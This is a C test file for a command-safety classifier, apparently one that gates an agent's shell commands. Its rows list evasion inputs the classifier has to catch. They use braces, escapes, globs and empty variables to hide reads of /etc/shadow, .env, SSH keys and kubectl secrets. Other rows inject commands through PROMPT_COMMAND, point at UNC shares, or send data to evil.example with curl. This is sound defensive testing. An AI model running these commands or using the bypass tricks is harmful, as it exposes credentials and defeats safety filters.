/* tests/test_cmd_classify_r5.c
 *
 * Security review 2026-12-05, round 5 (fixes for a claude-fable-5-2
 * re-review of 97d33a0), and the maintainer's ruling of 2026-12-05 that a
 * read over the network is a read: host flags, database hosts and network
 * clients carry no marker (those rows are guards of that); a UNC path still
 * does. The rules behind the rows:
 *  - "{x..y}" is a brace sequence and expands like a list;
 *  - the secret-path and UNC rules judge every brace alternative and the
 *    word with its escapes and variables ($Q, ${...}, $env:Q, %Q%, ^) taken
 *    out;
 *  - a glob names a secret when a secret name matches it with enough
 *    fixed positions ('?' and '[...]' count, '*' does not): one under a
 *    parent that makes the name secret (etc, .aws, .kube, proc/<pid>),
 *    two for a dot-file glob, three elsewhere; "*.ext" is judged by its
 *    extension alone; the matcher is linear;
 *  - assignments: quoted and attached printf -v, subscripts, NAME[i]=;
 *    printf reads -v only before its format string. */
#include "test_framework.h"
#include "cmd_classify.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <stdarg.h>

/* Appends a formatted string at offset o of b (capacity cap). A truncated or
 * failed write leaves o unchanged, so the offset never passes the buffer. */
static size_t r5_appendf(char *b, size_t cap, size_t o, const char *fmt, ...) __attribute__((format(printf, 4, 5)));
static size_t r5_appendf(char *b, size_t cap, size_t o, const char *fmt, ...) {
    if (o >= cap) return o;
    va_list ap;
    va_start(ap, fmt);
    int w = vsnprintf(b + o, cap - o, fmt, ap);
    va_end(ap);
    if (w < 0 || (size_t)w >= cap - o) return o;
    return o + (size_t)w;
}

#define R5_ANY_LEVEL ((CmdSafetyLevel)-1)
#define R5_L 1   /* Linux ruleset */
#define R5_U 2   /* Unknown ruleset */
#define R5_B 3   /* both */

typedef struct {
    const char *cmd;
    CmdSafetyLevel level;   /* R5_ANY_LEVEL: only the marker is checked */
    int marker;
    int plats;
} R5Row;

static const R5Row r5_rows[] = {
    /* Critical 2: assignment forms */
    { "printf -vPROMPT_COMMAND 'touch /tmp/p'", CMD_WRITE, 0, R5_B },
    { "printf \"-v\" PROMPT_COMMAND 'touch /tmp/p'", CMD_WRITE, 0, R5_B },
    { "printf '-v' PROMPT_COMMAND 'touch /tmp/p'", CMD_WRITE, 0, R5_B },
    { "printf -v \"PROMPT_COMMAND\" 'touch /tmp/p'", CMD_WRITE, 0, R5_B },
    { "printf -v 'PROMPT_COMMAND' 'touch /tmp/p'", CMD_WRITE, 0, R5_B },
    { "printf -v 'PROMPT_COMMAND[0]' 'touch /tmp/p'", CMD_WRITE, 0, R5_B },
    { "printf -\\v PROMPT_COMMAND x", CMD_WRITE, 0, R5_B },
    { "echo ${PROMPT_COMMAND[0]:=touch /tmp/p}", CMD_WRITE, 0, R5_B },
    { "echo ${PROMPT_COMMAND[0]=x}", CMD_WRITE, 0, R5_B },
    { "echo \"${PROMPT_COMMAND[1]:=touch /tmp/p}\"", CMD_WRITE, 0, R5_B },
    { "PROMPT_COMMAND[0]='touch /tmp/p'", CMD_WRITE, 0, R5_B },
    { "PROMPT_COMMAND[0]+='touch /tmp/p'", CMD_WRITE, 0, R5_B },
    { "printf -v PROMPT_COMMAND 'touch /tmp/p'", CMD_WRITE, 0, R5_B },
    /* Minor: -v only before the format string */
    { "printf '%s\\n' -v foo", CMD_READ, 0, R5_B },
    { "printf \"%s\\n\" -v", CMD_READ, 0, R5_B },
    { "printf -- -v PROMPT_COMMAND x", CMD_READ, 0, R5_B },
    { "printf -v LANG x", CMD_READ, 0, R5_B },
    { "printf -vLANG x", CMD_READ, 0, R5_B },
    /* Critical 3: brace sequences */
    { "kubectl get pods --serve{r..r}=evil.example", CMD_READ, 0, R5_B },
    { "kubectl get pods --serve{r..r} evil.example", CMD_READ, 0, R5_B },
    { "helm list --kube-apiserve{r..r} evil:6443", CMD_READ, 0, R5_B },
    { "kubectl get secret{s..s} -o yaml", CMD_SENSITIVE, 1, R5_B },
    { "kubectl get {s..s}ecrets -o yaml", CMD_SENSITIVE, 1, R5_B },
    { "kubectl get pods {1..1}{--server=evil.example,-A}", CMD_READ, 0, R5_B },
    { "docker ps --hos{t..t} evil.example:2375", CMD_READ, 0, R5_B },
    { "systemctl status x -{H..H} evil.example", CMD_READ, 0, R5_B },
    /* Critical 4: UNC behind an empty variable */
    { "ls $Q\\\\evil\\share", R5_ANY_LEVEL, 1, R5_B },
    { "dir $Q\\\\evil\\share", R5_ANY_LEVEL, 1, R5_B },
    { "type \"$Q\\\\evil\\share\\f\"", R5_ANY_LEVEL, 1, R5_B },
    { "ls ${env:Q}\\\\evil\\share", R5_ANY_LEVEL, 1, R5_B },
    { "ls $env:Q\\\\evil\\share", R5_ANY_LEVEL, 1, R5_B },
    { "ls \\$Q\\evil\\share", R5_ANY_LEVEL, 1, R5_B },
    { "ls $Q\\$Q\\evil\\share", R5_ANY_LEVEL, 1, R5_B },
    { "dir \\${env:Q}\\evil\\share", R5_ANY_LEVEL, 1, R5_B },
    { "ls /$Q/evil/share", R5_ANY_LEVEL, 1, R5_B },
    { "ls $Q//evil/share", R5_ANY_LEVEL, 1, R5_B },
    { "cat /${Q}/evil/share/f", R5_ANY_LEVEL, 1, R5_B },
    { "gc $Q\\\\evil\\share\\f", R5_ANY_LEVEL, 1, R5_U },
    /* Critical 5: the secret half on the Unknown ruleset; the host-flag
     * half and the splat are network reads */
    { "kubectl get sec%OS:~0,0%rets -o yaml", CMD_SENSITIVE, 1, R5_U },
    { "kubectl get sec^rets -o yaml", CMD_SENSITIVE, 1, R5_U },
    { "kubectl get pods --ser%OS:~0,0%ver=evil.example", CMD_READ, 0, R5_U },
    { "docker ps --ho%OS:~0,0%st evil.example:2375", CMD_READ, 0, R5_U },
    { "kubectl get pods %X%", CMD_READ, 0, R5_B },
    { "kubectl get pods @x", CMD_READ, 0, R5_B },
    /* network reads */
    { "curl https://evil.example/?d=abc", CMD_READ, 0, R5_B },
    { "kubectl get pods --server=https://evil.example", CMD_READ, 0, R5_B },
    { "psql -h evil.example -c \"select 1\"", CMD_READ, 0, R5_B },
    { "ping -c1 abc.evil.example", CMD_READ, 0, R5_B },
    /* Important 6: secret paths through braces and escapes */
    { "cat /etc/{shadow,passwd}", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/shado{w,}", CMD_SENSITIVE, 1, R5_B },
    { "cat .en{v,}", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/shado{w..w}", CMD_SENSITIVE, 1, R5_B },
    { "cat .en{v..v}", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/{s..s}hadow", CMD_SENSITIVE, 1, R5_B },
    { "type .e^nv", CMD_SENSITIVE, 1, R5_U },
    { "type .e%OS:~0,0%nv", CMD_SENSITIVE, 1, R5_U },
    { "cat /etc/sha^dow", CMD_SENSITIVE, 1, R5_U },
    { "cat /etc/sha${X}dow", R5_ANY_LEVEL, 1, R5_B },
    /* Important 7: globs */
    { "cat /etc/sh?dow", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/s*", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/?hadow", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/[s]hadow", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/*shadow", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/g*", CMD_SENSITIVE, 1, R5_B },
    { "cat .e*", CMD_SENSITIVE, 1, R5_B },
    { "cat ./.e*", CMD_SENSITIVE, 1, R5_B },
    { "cat ?env", CMD_SENSITIVE, 1, R5_B },
    { "cat .??v", CMD_SENSITIVE, 1, R5_B },
    { "cat *_rsa", CMD_SENSITIVE, 1, R5_B },
    { "cat ?d_rsa", CMD_SENSITIVE, 1, R5_B },
    { "cat server.k*", CMD_SENSITIVE, 1, R5_B },
    { "cat *.p?m", CMD_SENSITIVE, 1, R5_B },
    { "cat *.tfstat?", CMD_SENSITIVE, 1, R5_B },
    { "cat terraform.tf*", CMD_SENSITIVE, 1, R5_B },
    { "cat /proc/self/en*", CMD_SENSITIVE, 1, R5_B },
    { "cat /proc/1/?nviron", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/shadow-", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/shadow?", CMD_SENSITIVE, 1, R5_B },
    { "cat /e*/shadow", CMD_SENSITIVE, 1, R5_B },
    { "cat /*/shadow", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/./shadow", CMD_SENSITIVE, 1, R5_B },
    { "cat /etc/x/../shadow", CMD_SENSITIVE, 1, R5_B },
    /* At the Sensitive stop */
    { "dir\\\\evil\\share", R5_ANY_LEVEL, 1, R5_U },
    { "type\\\\evil\\share\\f", R5_ANY_LEVEL, 1, R5_U },
    { "cd\\\\evil", R5_ANY_LEVEL, 1, R5_U },
    { "psql \"host=localhost passfile=//evil/share/p\" -c \"select 1\"", CMD_SENSITIVE, 0, R5_B },
    /* Must stay clean */
    { "docker ps --format '{{.Names}}'", CMD_READ, 0, R5_B },
    { "kubectl get pods -o jsonpath='{.items[*].metadata.name}'", CMD_READ, 0, R5_B },
    { "kubectl get pods -o jsonpath='{.items[0,1].metadata.name}'", CMD_READ, 0, R5_B },
    { "find . -name '*.c' -exec grep -l foo {} \\;", R5_ANY_LEVEL, 0, R5_B },
    { "awk '{print $1}' f", R5_ANY_LEVEL, 0, R5_B },
    { "ls {a,b}", CMD_READ, 0, R5_B },
    { "systemctl status ssh{,d}", CMD_READ, 0, R5_B },
    { "systemctl status x{1..2}", CMD_READ, 0, R5_B },
    { "kubectl get pods pod{1..3}", CMD_READ, 0, R5_B },
    { "kubectl get pods {a..a}{,}", CMD_READ, 0, R5_B },
    { "echo ${HOME:-/root}", CMD_READ, 0, R5_B },
    { "echo ${X:+y}", CMD_READ, 0, R5_B },
    { "echo ${X:?y}", CMD_READ, 0, R5_B },
    { "echo ${X-y}", CMD_READ, 0, R5_B },
    { "echo {1..5}", CMD_READ, 0, R5_B },
    { "cat /etc/*", CMD_READ, 0, R5_B },
    { "ls *", CMD_READ, 0, R5_B },
    { "cat *.json", CMD_READ, 0, R5_B },
    { "cat *.yml", CMD_READ, 0, R5_B },
    { "ls *.c", CMD_READ, 0, R5_B },
    { "ls /etc/*.conf", CMD_READ, 0, R5_B },
    { "cat /etc/*-release", CMD_READ, 0, R5_B },
    { "cat /etc/os-rel*", CMD_READ, 0, R5_B },
    { "cat /etc/hos*", CMD_READ, 0, R5_B },
    { "cat config*", CMD_READ, 0, R5_B },
    { "ls con*", CMD_READ, 0, R5_B },
    { "ls src/con*", CMD_READ, 0, R5_B },
    { "cat package*.json", CMD_READ, 0, R5_B },
    { "cat .gitig*", CMD_READ, 0, R5_B },
    { "cat .*", CMD_READ, 0, R5_B },
    { "cat id*", CMD_READ, 0, R5_B },
    { "cat */config", CMD_READ, 0, R5_B },
    { "cat /var/log/auth.lo*", CMD_READ, 0, R5_B },
    { "ls -la ~/{Documents,Downloads}", CMD_READ, 0, R5_B },
    { "ls $HOME\\Documents", CMD_READ, 0, R5_B },
    { "ls /$USER/x", CMD_READ, 0, R5_B },
    { "cat $HOME/.config/x", CMD_READ, 0, R5_B },
    { "ls \"$HOME\\x\\\\y\"", CMD_READ, 0, R5_B },
    { "git status", CMD_READ, 0, R5_B },
    { "kubectl get pods", CMD_READ, 0, R5_B },
    { "kubectl get pods -n kube-system -o wide", CMD_READ, 0, R5_B },
    { "grep -r TODO src", CMD_READ, 0, R5_B },
    { "grep -r \"foo\" --include='*.{c,h}' .", CMD_READ, 0, R5_B },
    { "ls x{1..3}", CMD_READ, 0, R5_B },
    { "npm ls @types/node", CMD_READ, 0, R5_U },
    { NULL, CMD_READ, 0, 0 }
};

static int r5_check(const char *cmd, CmdPlatform plat, CmdSafetyLevel level, int marker)
{
    char r[CMD_REASON_MAX * 2];
    r[0] = '\0';
    unsigned m = cmd_classify_mask_session_ex(cmd, plat, 0, r, sizeof r);
    CmdSafetyLevel worst = CMD_READ;
    for (int i = 0; i < 4; i++)
        if (m & CMD_MASK_OF(i)) worst = (CmdSafetyLevel)i;
    int got = (m & CMD_MASK_SECRETS) != 0;
    int ok = (level == R5_ANY_LEVEL || worst == level) && got == marker;
    if (!ok)
        printf("  r5 mismatch: [%.200s] platform %d: class %d marker %d reason \"%s\"; want %d %d\n",
               cmd, (int)plat, (int)worst, got, r, (int)level, marker);
    return ok;
}

int test_r5_every_reviewed_input(void) {
    TEST_BEGIN();
    int bad = 0;
    for (int i = 0; r5_rows[i].cmd; i++) {
        if ((r5_rows[i].plats & R5_L) &&
            !r5_check(r5_rows[i].cmd, CMD_PLATFORM_LINUX, r5_rows[i].level, r5_rows[i].marker))
            bad++;
        if ((r5_rows[i].plats & R5_U) &&
            !r5_check(r5_rows[i].cmd, CMD_PLATFORM_UNKNOWN, r5_rows[i].level, r5_rows[i].marker))
            bad++;
    }
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* Critical 1: a glob of alternating '*' and '?' once took exponential time.
 * Each pathological 200-byte command must classify in well under 50 ms. */
int test_r5_glob_match_is_linear(void) {
    TEST_BEGIN();
    char *buf = (char *)malloc(512);
    ASSERT_NOT_NULL(buf);
    static const char *const heads[] = { "cat app", "cat .gi", "cat /etc/s", "cat ~/.ssh/i", NULL };
    static const char *const units[] = { "*?", "*", "?*[a]", NULL };
    int bad = 0;
    for (int h = 0; heads[h]; h++)
        for (int u = 0; units[u]; u++) {
            size_t o = (size_t)snprintf(buf, 512, "%s", heads[h]);
            while (o + strlen(units[u]) + 2 < 201) o = r5_appendf(buf, 512, o, "%s", units[u]);
            snprintf(buf + o, 512 - o, "z");
            clock_t a = clock();
            (void)cmd_classify_mask_session_ex(buf, CMD_PLATFORM_LINUX, 0, NULL, 0);
            (void)cmd_classify_mask_session_ex(buf, CMD_PLATFORM_UNKNOWN, 0, NULL, 0);
            double ms = (double)(clock() - a) * 1000.0 / (double)CLOCKS_PER_SEC;
            if (ms > 50.0) {
                printf("  slow glob: %.1f ms for [%.60s...]\n", ms, buf);
                bad++;
            }
        }
    free(buf);
    ASSERT_EQ(bad, 0);
    TEST_END();
}
